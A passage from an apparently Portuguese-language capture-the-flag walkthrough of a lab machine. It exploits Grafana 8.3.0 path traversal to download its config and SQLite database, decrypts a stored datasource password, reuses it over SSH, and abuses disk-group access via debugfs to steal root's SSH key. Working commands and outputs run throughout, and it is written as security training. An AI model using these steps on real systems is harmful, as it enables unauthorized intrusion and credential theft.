### 7.0 De onde vieram `/etc/grafana/grafana.ini` e `grafana.db`

Esses caminhos também vieram de conhecimento da estrutura padrão do produto, e
isso precisa ser declarado.

#### Primeira pista: tipo de instalação

O Nmap identificou OpenSSH de Ubuntu, e o `/etc/passwd` mostrou o usuário:

```text
grafana:x:113:117::/usr/share/grafana:/bin/false
```

O home `/usr/share/grafana` é compatível com uma instalação por pacote Deb em
Ubuntu. Isso cria a hipótese de que os caminhos padrão do pacote são usados.

A documentação oficial informa que pacotes Deb e RPM instalam a configuração em:

```text
/etc/grafana/grafana.ini
```

Referência: https://grafana.com/docs/grafana/latest/administration/provisioning/#configuration-file-locations

Portanto, `/etc/grafana/grafana.ini` não foi encontrado por `feroxbuster` e não
veio da resposta HTTP. Foi um caminho padrão pesquisado depois que o produto e o
tipo provável de instalação ficaram conhecidos.

#### Segunda pista: o próprio arquivo de configuração

O banco não foi escolhido apenas porque "Grafana costuma usar SQLite". A resposta
completa de `grafana.ini`, obtida durante a exploração original, continha:

```ini
[paths]
# Path to where grafana can store temp files, sessions, and the sqlite3 db (if that is used)
;data = /var/lib/grafana

[database]
# Either "mysql", "postgres" or "sqlite3", it's your choice
;type = sqlite3

# For "sqlite3" only, path relative to data_path setting
;path = grafana.db
```

O ponto e vírgula indica uma opção comentada, isto é, o default documentado, não
uma garantia absoluta de que não existe override por linha de comando ou variável
de ambiente. Mesmo assim, a combinação produz o candidato lógico:

```text
data path + database path
/var/lib/grafana + grafana.db
                  |
                  v
/var/lib/grafana/grafana.db
```

A requisição posterior retornou um SQLite válido nesse caminho, transformando a
hipótese em confirmação. Se ela retornasse erro, seria necessário procurar
overrides em arquivos de serviço, ambiente do processo ou outros backends.

### 7.1 Ler a configuração completa e observar os blocos relevantes

**Objetivo:** confirmar que o caminho padrão existe e obter, em uma única
resposta, as seções de paths, banco e segurança.

#### O que fazer

```bash
curl -sS --path-as-is --max-time 20 'http://192.168.135.181:3000/public/plugins/alertlist/../../../../../../../../etc/grafana/grafana.ini'
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `--path-as-is` | Preserva os componentes de travessia | Mantém o acesso ao handler vulnerável |
| oito `../` | Sai da árvore física do plugin | Mesma profundidade validada com `/etc/passwd` |
| `etc/grafana/grafana.ini` | Solicita a configuração padrão do pacote Linux | Caminho obtido da documentação de instalação do Grafana |

#### Saída obtida

A resposta real possuía centenas de linhas. Abaixo estão somente os trechos
relevantes (**saída truncada — a real é maior**):

```ini
[paths]
;data = /var/lib/grafana
;logs = /var/log/grafana
;plugins = /var/lib/grafana/plugins

[database]
;type = sqlite3
;path = grafana.db

[security]
;admin_user = admin
;admin_password = admin
;secret_key = SW2YcwTIb9zpOOhoPsMm
;encryption_provider = secretKey
```

#### O que observar

- `/var/lib/grafana` é o data path padrão.
- `grafana.db` é relativo ao data path.
- `secret_key` e `encryption_provider` explicam como segredos recuperáveis serão
  protegidos no banco.
- `admin_password = admin` é apenas o default inicial comentado; não devemos
  concluir que a senha atual do administrador continua sendo `admin`.

#### Por quê / Decisão

Agora os próximos caminhos vieram da própria resposta. Primeiro isolamos a seção
de segurança para evitar erro de leitura; depois testamos o caminho composto do
SQLite.

### 7.2 Extrair a seção de segurança da configuração

**Objetivo:** localizar a chave usada pelo Grafana para cifrar segredos recuperáveis.

#### O que fazer

```bash
curl -sS --path-as-is --max-time 20 'http://192.168.135.181:3000/public/plugins/alertlist/../../../../../../../../etc/grafana/grafana.ini' | sed -n '/^\[security\]/,/^\[/p' | sed -n '1,18p'
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `curl --path-as-is` | Mantém a travessia literal | Necessário para explorar a rota vulnerável |
| `etc/grafana/grafana.ini` | Caminho padrão da configuração | Contém a seção `[security]` |
| primeiro `sed -n` | Imprime da linha `[security]` até a próxima seção | Evita despejar centenas de linhas irrelevantes |
| segundo `sed -n '1,18p'` | Mantém as 18 primeiras linhas da seção filtrada | Mostra a chave e o provider, que são os campos necessários |

#### Saída obtida

```ini
[security]
# disable creation of admin user on first start
;disable_initial_admin_creation = false

# default admin user, created on startup
;admin_user = admin

# default admin password, can be changed before first start
;admin_password = admin

# used for signing
;secret_key = SW2YcwTIb9zpOOhoPsMm

# current key provider used for envelope encryption, default to static value specified by secret_key
;encryption_provider = secretKey

# list of configured key providers, space separated
;available_encryption_providers =
```

> A saída acima foi deliberadamente filtrada pelo comando para mostrar somente a parte útil; o arquivo real é muito maior.

#### O que observar

O caractere `;` indica que a linha está comentada e, portanto, o valor padrão é usado. Mesmo assim, o valor padrão da `secret_key` nesta instalação é explicitamente `SW2YcwTIb9zpOOhoPsMm`, e o provider configurado é `secretKey`.

#### Por quê / Decisão

A chave sozinha não é a senha. Precisamos do ciphertext armazenado no banco. O próximo passo baixa o SQLite inteiro para consulta local, evitando fazer parsing binário no terminal.

### 7.3 Baixar o banco do Grafana

**Objetivo:** obter uma cópia local do SQLite preservando os bytes exatamente como o servidor os retorna.

> ⚠️ **Atenção:** `-o /root/grafana.db` sobrescreve um arquivo local com o mesmo nome. Verifique o caminho antes de executar.

#### O que fazer

```bash
curl -sS --fail --path-as-is --max-time 30 'http://192.168.135.181:3000/public/plugins/alertlist/../../../../../../../../var/lib/grafana/grafana.db' -o /root/grafana.db
```

#### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sS` | Saída silenciosa com erros visíveis | Banco binário não deve ser impresso no terminal |
| `--fail` | Retorna erro em status HTTP 4xx/5xx | Impede salvar uma página de erro como se fosse SQLite |
| `--path-as-is` | Preserva os `../` | Mantém o payload vulnerável |
| `--max-time 30` | Timeout maior para download | O banco é maior que os arquivos de texto anteriores |
| `-o /root/grafana.db` | Salva bytes no arquivo local | Permite abrir a cópia com `sqlite3` |

#### Saída obtida

```text
```

O `curl` terminou com código `0` e não imprimiu conteúdo porque foi usado `-o`.

#### O que observar

Ausência de texto não significa falha. Em transferências com `-sS -o`, confirme o código de saída e valide o tipo do arquivo no passo seguinte.

#### Por quê / Decisão

Um arquivo HTML salvo por engano produziria erros ou resultados enganosos no `sqlite3`. Por isso, a validação de formato vem antes de qualquer consulta.

### 7.4 Validar o banco e enumerar tabelas

**Objetivo:** comprovar que o arquivo é SQLite e conhecer o esquema disponível.

#### O que fazer

```bash
file /root/grafana.db
sqlite3 /root/grafana.db '.tables'
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `file` | Identifica o formato pelo conteúdo | Confirma que não baixamos HTML ou JSON de erro |
| `sqlite3 /root/grafana.db` | Abre a cópia local | Não modifica o alvo |
| `'.tables'` | Meta-comando que lista tabelas | Revela onde procurar usuários, fontes e segredos |

#### Saída obtida

```text
/root/grafana.db: SQLite 3.x database, last written using SQLite version 3035004, file counter 394, database pages 187, cookie 0x138, schema 4, UTF-8, version-valid-for 394

alert                       ngalert_configuration
alert_configuration         org
alert_instance              org_user
alert_notification          permission
alert_notification_state    playlist
alert_rule                  playlist_item
alert_rule_tag              plugin_setting
alert_rule_version          preferences
annotation                  quota
annotation_tag              role
api_key                     seed_assignment
builtin_role                server_lock
cache_data                  session
dashboard                   short_url
dashboard_acl               star
dashboard_provisioning      tag
dashboard_snapshot          team
dashboard_tag               team_member
dashboard_version           team_role
data_keys                   temp_user
data_source                 test_data
kv_store                    user
library_element             user_auth
library_element_connection  user_auth_token
login_attempt               user_role
migration_log
```

#### O que observar

A tabela `data_source` é particularmente relevante: fontes de dados frequentemente armazenam usuário e senha que o Grafana usa para se conectar a Prometheus, bancos SQL ou APIs.

#### Por quê / Decisão

Como a porta 9090 já revelou Prometheus, a hipótese verificável é que `data_source` contenha a configuração e talvez a senha desse serviço. A consulta seguinte seleciona explicitamente os campos relacionados a autenticação.

---

## 8. Fase 5 - Localização da credencial cifrada

### 8.1 Consultar a fonte de dados

**Objetivo:** identificar usuário e segredo cifrado associados ao Prometheus.

#### O que fazer

```bash
sqlite3 -header -column /root/grafana.db 'SELECT id,name,type,url,user,password,basic_auth_user,basic_auth_password,secure_json_data FROM data_source;'
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `-header` | Imprime nomes das colunas | Evita confundir cada valor retornado |
| `-column` | Alinha a saída em colunas | Facilita identificar campos vazios e preenchidos |
| `SELECT` dos nove campos listados | Consulta apenas campos de autenticação e contexto | Reduz ruído e preserva a relação entre usuário e segredo |
| `secure_json_data` | Campo JSON para segredos cifrados | É onde o Grafana guarda senhas que precisa recuperar |

#### Saída obtida

```text
id  name        type        url                    user  password  basic_auth_user  basic_auth_password  secure_json_data
--  ----------  ----------  ---------------------  ----  --------  ---------------  -------------------  ------------------------------------------------------------------------------------
1   Prometheus  prometheus  http://localhost:9090                  sysadmin                              {"basicAuthPassword":"anBneWFNQ2z+IDGhz3a7wxaqjimuglSXTeMvhbvsveZwVzreNJSw+hsV4w=="}
```

#### O que observar

- A fonte aponta para `http://localhost:9090`, exatamente o serviço encontrado pelo Nmap.
- O usuário é `sysadmin`, também encontrado no `/etc/passwd`.
- O campo visível `basic_auth_password` está vazio; o segredo verdadeiro fica em `secure_json_data`.
- O valor termina em `==`, uma pista comum de Base64 com padding.

#### Por quê / Decisão

Agora temos todos os componentes necessários:

```text
secret_key = SW2YcwTIb9zpOOhoPsMm
ciphertext Base64 = anBneWFNQ2z+IDGhz3a7wxaqjimuglSXTeMvhbvsveZwVzreNJSw+hsV4w==
usuário associado = sysadmin
```

Antes de descriptografar, precisamos confirmar o algoritmo exato da versão 8.3.0 para não adivinhar salt, IV, modo AES ou número de iterações.

---

## 9. Fase 6 - Entendendo e revertendo a criptografia

### 9.1 Consultar a implementação oficial

O arquivo oficial usado como referência é:

```text
https://github.com/grafana/grafana/blob/v8.3.0/pkg/util/encryption.go
```

O código estabelece:

```go
const saltLength = 8

func encryptionKeyToBytes(secret, salt string) ([]byte, error) {
    return pbkdf2.Key([]byte(secret), []byte(salt), 10000, 32, sha256.New), nil
}
```

Na descriptografia CFB, ele separa:

```go
iv := payload[saltLength : saltLength+aes.BlockSize]
payload = payload[saltLength+aes.BlockSize:]
stream := cipher.NewCFBDecrypter(block, iv)
```

Isso elimina números mágicos:

- offset `8`: vem de `saltLength`;
- tamanho `16`: vem de `aes.BlockSize`;
- iterações `10000`: vem de `pbkdf2.Key`;
- chave `32` bytes: define AES-256;
- modo `CFB`: vem de `NewCFBDecrypter`.

### 9.2 Derivar salt, IV e chave AES

**Objetivo:** separar o payload Base64 e reproduzir a derivação de chave sem instalar dependências externas.

#### O que fazer

```bash
python3 -B -c "import base64,hashlib; p=base64.b64decode('anBneWFNQ2z+IDGhz3a7wxaqjimuglSXTeMvhbvsveZwVzreNJSw+hsV4w=='); print(p[:8].hex(),p[8:24].hex(),hashlib.pbkdf2_hmac('sha256',b'SW2YcwTIb9zpOOhoPsMm',p[:8],10000,32).hex())"
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `python3 -B` | Executa Python sem criar `.pyc` | Evita artefatos desnecessários |
| `-c` | Executa o código fornecido na linha de comando | Dispensa script externo |
| `base64.b64decode(valor_cifrado)` | Converte a representação textual em bytes | O AES opera sobre bytes, não sobre Base64 |
| `p[:8]` | Seleciona bytes 0 a 7 | Salt de 8 bytes definido pelo Grafana |
| `p[8:24]` | Seleciona 16 bytes a partir do offset 8 | IV AES, pois `aes.BlockSize` é 16 |
| `pbkdf2_hmac('sha256', segredo, salt, 10000, 32)` | Deriva chave com HMAC-SHA256 | Reproduz `pbkdf2.Key` do código oficial |
| `10000` | Número de iterações | Valor extraído do código, não escolhido arbitrariamente |
| `32` | Comprimento da chave em bytes | 32 bytes equivalem a AES-256 |
| `.hex()` | Imprime bytes em hexadecimal | Formato aceito por `openssl enc -K` e `-iv` |

#### Saída obtida

```text
6a706779614d436c fe2031a1cf76bbc316aa8e29ae825497 f5a68b9d0cd8cd3a9f635799c733fc495d77bbad2b3bf200fea421a186612e92
```

#### O que observar

A saída possui três valores, nesta ordem:

1. salt: `6a706779614d436c`;
2. IV: `fe2031a1cf76bbc316aa8e29ae825497`;
3. chave AES-256: `f5a68b9d0cd8cd3a9f635799c733fc495d77bbad2b3bf200fea421a186612e92`.

#### Por quê / Decisão

O OpenSSL precisa receber apenas o ciphertext. Portanto, depois de decodificar Base64, descartamos os primeiros 24 bytes: 8 do salt + 16 do IV.

### 9.3 Descriptografar com OpenSSL

**Objetivo:** aplicar AES-256-CFB com a chave e o IV derivados.

> ⚠️ **Atenção:** `dd` é frequentemente uma ferramenta destrutiva quando escreve em dispositivos. Aqui ela apenas lê da entrada padrão e escreve na saída padrão; não há `of=` nem dispositivo de destino.

#### O que fazer

```bash
printf '%s' 'anBneWFNQ2z+IDGhz3a7wxaqjimuglSXTeMvhbvsveZwVzreNJSw+hsV4w==' | base64 -d | dd bs=1 skip=24 status=none | openssl enc -d -aes-256-cfb -K f5a68b9d0cd8cd3a9f635799c733fc495d77bbad2b3bf200fea421a186612e92 -iv fe2031a1cf76bbc316aa8e29ae825497
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `printf '%s'` | Emite Base64 sem newline adicional | Garante entrada previsível |
| `base64 -d` | Decodifica para bytes brutos | Recupera salt, IV e ciphertext |
| `dd bs=1 skip=24` | Pula exatamente 24 bytes | Remove 8 bytes de salt e 16 de IV |
| `status=none` | Oculta estatísticas do `dd` | Deixa somente o plaintext na saída |
| `openssl enc -d` | Seleciona descriptografia | Queremos reverter o ciphertext |
| `-aes-256-cfb` | Define AES de 256 bits no modo CFB | Corresponde à implementação do Grafana |
| `-K` seguido da chave hexadecimal | Informa chave hexadecimal | É a chave PBKDF2 derivada no passo anterior |
| `-iv` seguido do IV hexadecimal | Informa IV hexadecimal | É o IV extraído dos bytes 8 a 23 |

#### Saída obtida

```text
SuperSecureP@ssw0rd
```

#### O que observar

O resultado é texto legível e tem formato plausível de senha. A combinação candidata para validação é:

```text
sysadmin : SuperSecureP@ssw0rd
```

#### Por quê / Decisão

Uma descriptografia produzir texto legível não prova reutilização no SSH. O próximo passo é uma validação controlada e única contra a porta 22 já confirmada.

---

## 10. Fase 7 - Acesso inicial por SSH

### 10.1 Confirmar a presença do `sshpass`

**Objetivo:** verificar a ferramenta antes de usá-la para um teste automatizado de credencial.

#### O que fazer

```bash
which sshpass
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `which` | Procura o executável no `PATH` | Evita que o comando SSH falhe por ferramenta ausente |
| `sshpass` | Nome do binário procurado | Permite fornecer senha sem prompt interativo |

#### Saída obtida

```text
/usr/bin/sshpass
```

#### O que observar

O caminho confirma que a ferramenta está instalada e pronta.

#### Por quê / Decisão

Podemos validar a credencial e coletar a identidade em uma única conexão.

### 10.2 Validar a senha no SSH e identificar grupos

> ⚠️ **Atenção:** `sshpass -p` expõe a senha na linha de comando e possivelmente no histórico/process list. Em ambiente real, prefira prompt interativo ou arquivo protegido; aqui foi usado somente no laboratório autorizado.

**Objetivo:** confirmar login, UID, grupos e sistema operacional.

#### O que fazer

```bash
sshpass -p 'SuperSecureP@ssw0rd' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sysadmin@192.168.135.181 'id; uname -a'
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `sshpass -p 'SuperSecureP@ssw0rd'` | Entrega a senha ao cliente SSH | Automatiza uma única validação |
| `ssh` | Cliente Secure Shell | A porta 22 foi confirmada pelo Nmap |
| `StrictHostKeyChecking=no` | Aceita a chave de host sem prompt | Evita bloqueio interativo no lab |
| `UserKnownHostsFile=/dev/null` | Não grava a chave do lab em `known_hosts` | Evita conflito após reset da máquina |
| `sysadmin@192.168.135.181` | Usuário e alvo | Ambos vieram de evidências anteriores |
| `'id; uname -a'` | Executa identidade e informações do kernel | Confirma privilégio e plataforma |

#### Saída obtida

Os avisos repetitivos sobre `known_hosts` e troca de chaves pós-quântica foram omitidos (**saída truncada - a real é maior**). A saída dos comandos remotos foi:

```text
uid=1001(sysadmin) gid=1001(sysadmin) groups=1001(sysadmin),6(disk)
Linux fanatastic 5.4.0-97-generic #110-Ubuntu SMP Thu Jan 13 18:22:13 UTC 2022 x86_64 x86_64 x86_64 GNU/Linux
```

#### O que observar

O dado crítico não é apenas `uid=1001`. É a associação adicional ao grupo `6(disk)`. O grupo `disk` normalmente possui acesso de leitura/escrita aos dispositivos de bloco, criando um vetor direto para dados pertencentes ao root.

#### Por quê / Decisão

A credencial foi reutilizada com sucesso. Antes de explorar `disk`, coletamos a flag de usuário e verificamos se existe uma rota sudo mais simples.

---

## 11. Fase 8 - Enumeração local e flag de usuário

### 11.1 Testar sudo e listar o diretório home

> ⚠️ **Atenção:** este comando usa `sshpass -p`, expondo temporariamente a senha na linha de comando do ambiente de laboratório.

**Objetivo:** verificar sudo sem prompt, descobrir o nome da flag pela listagem e somente então lê-la.

#### O que fazer

```bash
sshpass -p 'SuperSecureP@ssw0rd' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sysadmin@192.168.135.181 'id; sudo -n -l 2>&1 || true; ls -la /home/sysadmin; cat /home/sysadmin/local.txt'
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `sudo -n -l` | Lista privilégios sudo sem solicitar senha | Testa rapidamente se há regra NOPASSWD |
| `2>&1` | Junta stderr ao stdout | Mantém a mensagem do sudo na evidência |
| `|| true` | Continua mesmo se sudo retornar erro | Permite executar `ls` e `cat` na mesma sessão |
| `ls -la /home/sysadmin` | Lista inclusive ocultos com detalhes | Revela `local.txt` antes de tentar lê-lo |
| `cat /home/sysadmin/local.txt` | Lê a flag encontrada | Valida acesso do usuário |

#### Saída obtida

Os avisos repetitivos do cliente SSH foram omitidos (**saída truncada - a real é maior**). A saída dos comandos remotos foi:

```text
uid=1001(sysadmin) gid=1001(sysadmin) groups=1001(sysadmin),6(disk)
sudo: a password is required
total 28
drwxr-xr-x 3 sysadmin sysadmin 4096 Jul 13 13:24 .
drwxr-xr-x 3 root     root     4096 Feb  4  2022 ..
lrwxrwxrwx 1 root     root        9 Feb  4  2022 .bash_history -> /dev/null
-rw-r--r-- 1 sysadmin sysadmin  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 sysadmin sysadmin 3771 Feb 25  2020 .bashrc
drwx------ 2 sysadmin sysadmin 4096 Jul 13 13:24 .cache
-rw-r--r-- 1 sysadmin sysadmin  807 Feb 25  2020 .profile
-rw------- 1 sysadmin sysadmin   33 Jul 13 13:20 local.txt
0cad0af205710a54c6febd0883807c23
```

#### O que observar

- Não há sudo sem senha; `sudo -n` se recusou a abrir prompt.
- `local.txt` foi revelado por `ls` e é legível pelo próprio `sysadmin`.
- A associação ao grupo `disk` permanece o caminho mais promissor.

#### Por quê / Decisão

O próximo problema é identificar qual dispositivo contém `/`. Não devemos adivinhar `/dev/sda1` ou `/dev/sda2`; o valor precisa vir de `findmnt` e `lsblk`.

---

## 12. Fase 9 - Escalação via grupo disk e debugfs

### 12.1 Identificar o dispositivo do filesystem raiz

> ⚠️ **Atenção:** este comando ainda usa `sshpass -p`; a senha fica visível na linha de comando durante a execução.

**Objetivo:** mapear `/` para o dispositivo correto e confirmar o tipo de filesystem.

#### O que fazer

```bash
sshpass -p 'SuperSecureP@ssw0rd' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sysadmin@192.168.135.181 'findmnt /; lsblk -o NAME,FSTYPE,SIZE,MOUNTPOINT'
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `findmnt /` | Mostra a origem da montagem raiz | Gera o nome `/dev/sda2`, sem número mágico |
| `lsblk` | Lista dispositivos de bloco | Confirma partições, tamanho e mountpoint |
| `-o NAME,FSTYPE,SIZE,MOUNTPOINT` | Seleciona colunas compatíveis com esta versão | Mostra o necessário sem ruído |

#### Saída obtida

Os avisos repetitivos do cliente SSH foram omitidos (**saída truncada - a real é maior**). A saída dos comandos remotos foi:

```text
TARGET SOURCE    FSTYPE OPTIONS
/      /dev/sda2 ext4   rw,relatime
NAME   FSTYPE    SIZE MOUNTPOINT
loop0  squashfs 61.9M /snap/core20/1328
loop1  squashfs 67.2M /snap/lxd/21835
loop2  squashfs 55.4M /snap/core18/2128
loop3  squashfs 55.5M /snap/core18/2284
loop4  squashfs 70.3M /snap/lxd/21029
loop5  squashfs 32.3M /snap/snapd/12883
loop6  squashfs 43.4M /snap/snapd/14549
sda               10G
├─sda1             1M
└─sda2 ext4       10G /
sr0             1024M
```

#### O que observar

- `/` vem de `/dev/sda2`.
- O filesystem é `ext4`, suportado pelo `debugfs`.
- `/dev/sda1` tem apenas 1 MiB e não é a raiz; usar a partição errada falharia.

#### Por quê / Decisão

O dispositivo correto agora foi derivado da saída, não presumido. Como o usuário pertence ao grupo `disk`, testamos leitura somente leitura do diretório `/root/.ssh` através do `debugfs`.

### 12.2 Listar o diretório SSH do root via debugfs

> ⚠️ **Atenção:** o bloco mostra `authorized_keys`, mas não modifica esse arquivo. O `debugfs -R` com a operação `ls -l /root/.ssh` usado aqui é somente leitura. O comando ainda usa `sshpass -p`.

**Objetivo:** confirmar que existe uma chave privada antes de extrair qualquer arquivo.

#### O que fazer

```bash
sshpass -p 'SuperSecureP@ssw0rd' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sysadmin@192.168.135.181 "debugfs -R 'ls -l /root/.ssh' /dev/sda2 2>/dev/null"
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `debugfs` | Interpreta estruturas ext2/ext3/ext4 no dispositivo | Contorna a navegação normal pelo filesystem montado |
| `-R 'ls -l /root/.ssh'` | Executa uma única requisição e encerra | Lista arquivos sem abrir shell interativo do debugfs |
| `/dev/sda2` | Dispositivo raiz | Foi obtido no passo anterior |
| `2>/dev/null` | Oculta banner informativo do debugfs | Mantém a listagem limpa; não esconde a saída SSH externa |

#### Saída obtida

Os avisos repetitivos do cliente SSH foram omitidos (**saída truncada - a real é maior**). A listagem produzida pelo `debugfs` foi:

```text
 534658   40700 (2)      0      0    4096  4-Feb-2022 09:20 .
 524291   40700 (2)      0      0    4096 13-Jul-2026 13:20 ..
 534659  100600 (1)      0      0     565  4-Feb-2022 09:20 authorized_keys
 534576  100600 (1)      0      0    2590  4-Feb-2022 09:20 id_rsa
 541822  100644 (1)      0      0     565  4-Feb-2022 09:20 id_rsa.pub
```

#### O que observar

- `id_rsa` existe, tem 2.590 bytes e pertence ao UID/GID 0.
- O inode `534576` identifica o arquivo internamente, embora o `dump` possa usar o caminho diretamente.
- A presença de `authorized_keys` sugere que a chave pública correspondente é aceita para login do root.

#### Por quê / Decisão

Agora existe evidência de uma chave privada real. Em vez de imprimir material sensível no terminal, o `debugfs dump` gravará uma cópia temporária controlada, que será transferida com SCP.

### 12.3 Extrair a chave para `/tmp` no alvo

> ⚠️ **Atenção:** este passo cria `/tmp/root_id_rsa` no alvo e usa `chmod 600`. Ele não modifica a chave original em `/root/.ssh`, mas deixa um artefato temporário que deve ser removido ao final de um pentest real. Também usa `sshpass -p`.

**Objetivo:** copiar a chave para um caminho que `sysadmin` possa transferir sem exibi-la na tela.

#### O que fazer

```bash
sshpass -p 'SuperSecureP@ssw0rd' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sysadmin@192.168.135.181 "debugfs -R 'dump /root/.ssh/id_rsa /tmp/root_id_rsa' /dev/sda2 2>/dev/null; chmod 600 /tmp/root_id_rsa; ls -l /tmp/root_id_rsa"
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `dump origem destino` | Copia um arquivo do ext4 bruto para o filesystem montado | Extrai a chave sem precisar ler `/root` pelo caminho normal |
| `/tmp/root_id_rsa` | Destino temporário | `/tmp` é gravável pelo usuário e fácil de transferir |
| `chmod 600` | Permite somente leitura/escrita do dono | O OpenSSH rejeita chaves privadas com permissão ampla |
| `ls -l` | Verifica dono, permissão e tamanho | Confirma que o dump produziu 2.590 bytes |

#### Saída obtida

Os avisos repetitivos do cliente SSH foram omitidos (**saída truncada - a real é maior**). A verificação do arquivo remoto foi:

```text
-rw------- 1 sysadmin sysadmin 2590 Jul 13 13:24 /tmp/root_id_rsa
```

#### O que observar

O tamanho coincide exatamente com o tamanho visto dentro do `debugfs`. O dono da cópia é `sysadmin`, pois foi esse processo que criou o arquivo de destino.

#### Por quê / Decisão

A chave agora está acessível ao SCP. O passo seguinte transfere, protege e valida a chave localmente antes de tentar login.

### 12.4 Transferir e validar a chave

> ⚠️ **Atenção:** o SCP abaixo usa `sshpass -p` e sobrescreve `/root/root_id_rsa` se ele já existir. O `chmod 600` altera as permissões da cópia local.

**Objetivo:** trazer a chave ao atacante e verificar sua integridade criptográfica.

#### O que fazer

```bash
sshpass -p 'SuperSecureP@ssw0rd' scp -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sysadmin@192.168.135.181:/tmp/root_id_rsa /root/root_id_rsa
chmod 600 /root/root_id_rsa
ssh-keygen -y -f /root/root_id_rsa
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `scp origem destino` | Copia arquivo sobre SSH | Reutiliza o acesso já validado de `sysadmin` |
| `:/tmp/root_id_rsa` | Caminho remoto | É o artefato criado no passo anterior |
| `/root/root_id_rsa` | Caminho local | Nome claro e acesso restrito ao root local |
| `chmod 600` | Restringe a chave ao dono | Requisito de segurança do cliente OpenSSH |
| `ssh-keygen -y` | Deriva a chave pública a partir da privada | Se falhar, a chave está vazia, corrompida ou em formato incompatível |
| `-f /root/root_id_rsa` | Seleciona a chave privada | Valida exatamente o arquivo transferido |

#### Saída obtida

Os avisos repetitivos do SCP foram omitidos (**saída truncada - a real é maior**). O comando `ssh-keygen`, executado localmente, retornou:

```text
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDPUv+tt4lwk5zlPguml2nShWdfQyCl9oGNbbkzLd98B4lN4nAzX9Fga2cHKOcECKx0Cypy28aNkvpN7A3hA0zR7DmoPYFBRTfxu+rWVF29toPWb5ZmSGnoMmtuLjYwoJR5MxjkAQ8E97iQcE3b3gGJTJya0vNDPmAn30BRJBrn2bpAmyjhiULs4KzvGQMDFImkTnrPXJqJj7LiXZqQjFsDPtNWYmBGeGMnhlG5XZNi5KiUmJI15TIhROjN9EqXnpmzx/9ADg930C9Itk836z8g0BQt3HOBXdf3EdiHY19F7yHDUm7054ln2WpA0G0WuK3R6SmTvkInZnoAwNXm02URyLHB/+cyGNBvtD86HinuJ68GTjt/m3Z0qVOxbDiKrUBfcVUDrmfZN8Ppw0hKObF9C9fMxM+uzwo7ukfMxVBlm6Q4jA4QrC5l83EiDiuIZC/LgKz7dzjDTbZQnygffqK2COulrgJ765GiZiBG2EMtpM2aTnZNtmXSmDwB0NcHRJs= root@ubuntu
```

#### O que observar

`ssh-keygen` conseguiu derivar uma chave RSA pública e o comentário final é `root@ubuntu`. Isso valida a integridade, mas ainda não prova que o SSH do alvo a aceita.

#### Por quê / Decisão

O teste final deve usar `IdentitiesOnly=yes` para forçar o cliente a apresentar exatamente a chave extraída, sem misturar chaves do agente SSH local.

---

## 13. Fase 10 - Login como root e flags

### 13.1 Confirmar UID 0 e localizar as flags

**Objetivo:** autenticar com a chave, confirmar root e listar os diretórios antes de ler os arquivos de prova.

#### O que fazer

```bash
ssh -i /root/root_id_rsa -o IdentitiesOnly=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@192.168.135.181 'id; hostname; ls -la /root; ls -la /home/sysadmin'
```

#### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `-i /root/root_id_rsa` | Seleciona a chave privada extraída | É a credencial obtida com `debugfs` |
| `IdentitiesOnly=yes` | Apresenta apenas identidades especificadas | Evita que muitas chaves do ssh-agent causem rejeição |
| `root@192.168.135.181` | Solicita sessão diretamente como root | A chave pública indicava `root@ubuntu` |
| `id` | Exibe UID, GID e grupos | Evidência definitiva de privilégio |
| `hostname` | Identifica o host comprometido | Confirma que a sessão está no alvo correto |
| `ls -la` | Lista todos os arquivos | Revela `proof.txt` e `local.txt` antes da leitura |

#### Saída obtida

Os avisos repetitivos do cliente SSH foram omitidos (**saída truncada - a real é maior**). A saída dos comandos remotos foi:

```text
uid=0(root) gid=0(root) groups=0(root)
fanatastic
total 40
drwx------  6 root root 4096 Jul 13 13:20 .
drwxr-xr-x 20 root root 4096 Jan  7  2021 ..
lrwxrwxrwx  1 root root    9 Feb  4  2022 .bash_history -> /dev/null
-rw-r--r--  1 root root 3106 Dec  5  2019 .bashrc
drwx------  2 root root 4096 Mar  1  2022 .cache
drwxr-xr-x  3 root root 4096 Jan  7  2021 .local
-rw-r--r--  1 root root  161 Dec  5  2019 .profile
drwx------  2 root root 4096 Feb  4  2022 .ssh
-rw-r--r--  1 root root  165 Feb  4  2022 .wget-hsts
-rw-------  1 root root   33 Jul 13 13:20 proof.txt
drwxr-xr-x  3 root root 4096 Jan  7  2021 snap
total 28
drwxr-xr-x 3 sysadmin sysadmin 4096 Jul 13 13:24 .
drwxr-xr-x 3 root     root     4096 Feb  4  2022 ..
lrwxrwxrwx 1 root     root        9 Feb  4  2022 .bash_history -> /dev/null
-rw-r--r-- 1 sysadmin sysadmin  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 sysadmin sysadmin 3771 Feb 25  2020 .bashrc
drwx------ 2 sysadmin sysadmin 4096 Jul 13 13:24 .cache
